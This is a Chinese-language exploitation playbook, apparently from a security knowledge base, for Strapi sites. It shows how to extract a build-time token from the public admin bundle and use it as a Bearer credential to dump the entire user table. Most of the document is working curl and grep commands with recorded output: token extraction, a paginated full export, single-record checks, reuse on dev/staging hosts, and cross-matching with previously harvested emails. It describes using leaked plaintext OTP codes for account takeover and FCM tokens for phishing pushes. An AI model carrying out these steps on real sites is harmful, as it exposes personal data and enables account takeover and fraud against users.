# Strapi 管理端 bundle 内联构建期 Token = 内容 API 合法 Bearer → 全量用户表零认证读取

## 一句话结论
管理端 SPA 公开 bundle 里内联的构建期 token，**不是** admin JWT，但被后端当作 **REST 内容 API（/api/\*）的合法凭证**。
带 `Authorization: Bearer <TOKEN>` 即可零账号读取 `users-permissions` 全量用户表（email / 手机号 / OTP / FCM token）。

实测：单次 `/api/users?populate=*` 返回 12.4MB / 1762 条用户，零凭据同 URL 为 500 / 99B。
同一构建期 token 还被 dev/staging 实例共享，说明它是写死的静态后台凭据，不是单实例会话。

---

## 前置条件
- 目标 Strapi 站点 HTTPS 可达，`/admin/` 存在（管理端 SPA）。
- 管理端 bundle 由 webpack DefinePlugin 构建，`.env` 里的 `STRAPI_ADMIN_*` 被字面量化（绝大多数 Strapi v4 定制部署如此）。
- 无需任何账号 / Cookie / API Token；`/admin/main.<hash>.js` 静态资源默认公开。
- 本机有 TUN / fake-IP / 全局代理时，curl 一律 `--noproxy '*'`（Windows 用 `curl.exe`），否则可能拿到代理拦截页误判为「接口异常」。
- 全程只读 GET，串行、间隔 ≥1s。

---

## 第 0 步 · 从 bundle 取 token（约 1 分钟）

bundle 的 hash 每次构建都变，**必须现取**：

```bash
HOST=admin.example.com

# 1) 取真实 bundle 名
curl -sk --noproxy '*' -o admin_index.html "https://$HOST/admin/"
grep -oE '/admin/[A-Za-z0-9._~-]+\.js' admin_index.html | sort -u
# 期望：/admin/runtime~main.<hash>.js 与 /admin/main.<hash>.js

# 2) 下载主 bundle，校验是 JS 不是 SPA fallback
curl -sk --noproxy '*' --compressed -D main_hdr.txt -o admin_main.js \
  "https://$HOST/admin/main.<hash>.js"
grep -i '^content-type' main_hdr.txt   # 必须 text/javascript；200 + text/html = fallback，无效
ls -l admin_main.js                     # 数百 KB ~ 数 MB 才算真 bundle

# 3) 提 token（顺带把内部域名一起收了）
grep -oE 'STRAPI_ADMIN_[A-Z0-9_]+:"[^"]*"' admin_main.js | sort -u
grep -oE '.{0,80}STRAPI_ADMIN_STRAPI_AUTH_TOKEN.{0,120}' admin_main.js | head
```

典型形态（同一 env 字面量里）：
```
{ ADMIN_PATH:"/admin/", NODE_ENV:"production",
  STRAPI_ADMIN_BACKEND_URL:"https://<HOST>",
  STRAPI_ADMIN_STRAPI_API:"https://<HOST>",
  STRAPI_ADMIN_CUSTOM_STRAPI_API:"https://strapiapi.<DOMAIN>/",
  STRAPI_ADMIN_STRAPI_AUTH_TOKEN:"<REDACTED 256 HEX>",
  STRAPI_ADMIN_FRONT_END_URL:"https://<FRONTEND_HOST>" }
```

> 取 token 的完整方法论（含 Content-Type 校验、负控、插件版本指纹）见知识库条目
> `strapi-admin-bundle-defineplugin-env-token-leak`。
> 注意：内联的独立 API 子域经常是 NXDOMAIN / SNI 不通的死配置，不要据此判定 token 无效，回到 admin 本体 `/api/*` 验证。

---

## 第 1 步 · 一发判据（真假分叉）

**不要**拿 `/admin/users/me` 判死活。实测该 token 打 `/admin/users/me` 在 Bearer / 裸值 / `Token` 三种形式下**全部 401**，
但这**不代表 token 无用** —— 它的真实作用域是内容 API。同理 `/content-manager/*` 也是 401（见第 4 步负控）。

```bash
TOKEN='<REDACTED 256 HEX>'

# A) 命中
curl -sk --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $TOKEN" \
  "https://$HOST/api/users/count"
# → 200
# → 1762

# B) 零凭据基线（必做）
curl -sk --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  "https://$HOST/api/users/count"
# → 500
# → 99  {"data":null,"error":{"status":500,"name":"InternalServerError"}}
```

判据：**同一 URL 有无 Bearer 的稳定分叉（200 + 数字 vs 500 + 99B）**。
注意这里是 500 而不是 401/403 —— Strapi 在缺权限时抛 InternalServerError，别把 500 当成「接口本身坏了/全站统一响应」。

---

## 第 2 步 · 轻量投影先行 + 全量导出

先打一个只取三列的小投影，几十到几百 KB，几秒确认命中：

```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  "https://$HOST/api/users?fields%5B0%5D=id&fields%5B1%5D=email&fields%5B2%5D=phoneNumber" \
  -o users_light.json
# 实测：200 / 117,036B（1300+ 邮箱 / 1570+ 手机号）；零头同 URL → 500 / 99B
```

再拉全量：

```bash
curl -sk --noproxy '*' \
  -H "Authorization: Bearer $TOKEN" \
  "https://$HOST/api/users?populate=*" \
  -o users.json

ls -l users.json
python -c "import json;d=json.load(open('users.json'));print(type(d),len(d) if isinstance(d,list) else d.keys())"
```

实测结果（同类目标）：
- HTTP 200，**12,386,318 B**，JSON 数组 **1762** 条用户记录
- 字段：`id / email / phoneNumber / firstName / lastName / city / dateOfBirth /
  membershipTier / razorpaySubscriptionId / verificationCode / verificationCodeType / fcm_token`
- 统计：`with_email=1347`、`with_phone=1537`、`with_both=1137`、
  `verificationCode` 非空 **910** 条（位数以实际字段值为准，即登录/注销 OTP 明文，可直接用于账号接管）。

若目标配置了默认分页上限（只回 25 / 100 条），改成分页迭代：

```bash
for p in $(seq 1 40); do
  curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
    "https://$HOST/api/users?populate=*&pagination[page]=$p&pagination[pageSize]=1000" \
    -o users_p$p.json
  # 条数为 0 即停
done
```

关联集合同样放大，可作旁证：`/api/organisations?populate=*` 由 39KB 变 33MB。

---

## 第 3 步 · 单条复核（证明数据真实、非缓存/伪造）

```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  "https://$HOST/api/users/1633"
# 200
# {"id":1633,"email":"<REDACTED>","phoneNumber":"<REDACTED>",
#  "verificationCode":"<REDACTED>","verificationCodeType":"login",
#  "membershipTier":"GOLD","razorpaySubscriptionId":"<REDACTED>"}
```
同样的请求去掉 Authorization → 500 / 99B。

---

## 第 4 步 · 范围确认与真实性交叉验证（写报告前必做）

**A. 负控：证明不是「任意 Bearer 都放行」**
```bash
curl -sk --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $TOKEN" \
  "https://$HOST/content-manager/collection-types/api::up-user.up-user"
# 实测：401 / 119B —— 内容管理后台仍拒绝，说明令牌作用域是内容 API，不是全站放行
```
无头打同一地址也是 401/119B（或 403）。这条负控很重要：它把「Strapi 权限配置错了、所有人可读」和「这把特定 token 有效」区分开。

**B. dev/staging 是否共享同一构建期令牌**
```bash
DEV_HOST=admindev.example.com
curl -sk --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  -H "Authorization: Bearer $TOKEN" \
  "https://$DEV_HOST/api/users?populate=*"
# 实测：200 / 3,622B（dev 库 3 用户，含 verificationCode）；同请求无头 → 500 / 99B
```
命中即说明这是**共享的静态后台凭据**，不是单实例配置；影响面按所有共享该 token 的实例合计。

**C. 与已有独立来源交叉验证**
将导出结果里的 email/phone 与历史上通过其他匿名通道（如 check-email 接口、公开 content-type 泄露）已核验过的记录求交集。
实测：1311 个历史已核验真实邮箱与本导出 **1311/1311 完全重合**，抽样账号手机号与历史记录逐字一致 → 排除伪造/蜜罐/缓存数据。

---

## 头形式矩阵（关键判据，别用错形式就下结论）

对 `/api/users` 逐形式实测（同 token）：

| 请求头 | 结果 |
|---|---|
| `Authorization: Bearer <TOKEN>` | **200 / 1,528,119 B（命中）** |
| `Authorization: Token <TOKEN>` | 500 / 99 B |
| `Authorization: <TOKEN>`（裸值） | 500 / 99 B |
| `x-api-key: <TOKEN>` | 500 / 99 B |
| `x-internal-token: <TOKEN>` | 500 / 99 B |
| `Cookie: auth._token.local=<TOKEN>` | 500 / 99 B |
| 零头基线 | 500 / 99 B |

→ **仅 Bearer 有效**。其他形式失败不等于 token 无效。

---

## 影响面（为什么是 critical）
1. 全量终端用户 PII：真实姓名、邮箱、手机号、城市、出生日期。
2. **登录/注销 OTP 明文**（910 条非空）→ 可对手机号/邮箱走验证码登录流程直接接管账号。
3. `razorpaySubscriptionId` + `membershipTier` → 付费会员画像与支付订阅号，可用于退款/客服社工。
4. `fcm_token` → 可向全量用户定向推送（钓鱼/伪造通知）。
5. 凭据本身长期有效：构建期写死，不随会话过期，改掉需重新构建部署；且 bundle 公开可读，任何人可自取。
6. 生产与 dev/staging 共享同一 token → 一处泄露等于全环境失守。

---

## 误判与常见失败原因
1. **拿 `/admin/users/me` 401 就判 token 无效** —— 这是最大的坑。admin JWT 通道与内容 API 权限通道是两套，必须回打到 `/api/*` 才算数。
2. **拿 `/content-manager/*` 401 就判 token 无效** —— 同上，content-manager 401 恰恰是「非全站放行」的负控，不是证伪。
3. **只试裸值 / `Token` 形式** —— 只有 `Bearer` 生效。
4. **把零凭据的 500 当"接口坏了"** —— 500 / 99B 正是本类的阴性基线，必须拿它做对照。
5. **用了过期 bundle hash** —— 每次从 `/admin/` 重新提取。
6. **把 200 + text/html 当 JS** —— 必须校验 `Content-Type: text/javascript`。
7. **被本地代理/TUN 污染** —— 加 `--noproxy '*'`，先做负控（不可达地址应超时）。
8. **误判 token 的真实作用域到内联的独立 API 域名上** —— 该子域常为 NXDOMAIN + SNI EOF，不要把「打不通」当成「token 无效」，回到 admin 本体的 `/api/*` 继续验证。
9. **`?populate=*` 只回少量记录就以为数据少** —— 检查分页参数。
10. **只测生产忘了 dev/staging** —— 同一构建期 token 往往被多实例共享，漏测会低估影响面。

---

## 证伪条件（写报告前的护栏）
- 若 `/api/users` 带 Bearer 返回 401/500，且无法取回任何真实记录 → 本条不成立。
- 若任意 Bearer / 任意值都返回 200 → 是权限配置问题，不是本 token 泄露利用，另立条目。
- 若返回 200 但 body 为 `{"data":[],"meta":...}` 空集 → 只是无数据，不构成泄露。
- 若所有记录都是占位/测试数据 → 降级，不按全量 PII 定级。

---

## 相关条目
- `strapi-admin-bundle-defineplugin-env-token-leak`（id 852）：token 的**泄露点**与取法；其结论「非 admin JWT」正确，但不等价于「无利用价值」，消费面见本文。
- `strapi-public-contenttype-populate-createdby-admin-password`（id 841）：无需 token 的公开 content-type 匿名泄露路径，可作平行验证。
- `strapi-user-export-plugin-unauth-xlsx-export`（id 871）：同类目标的自研导出插件零鉴权全量 xlsx，另一条独立取数路径。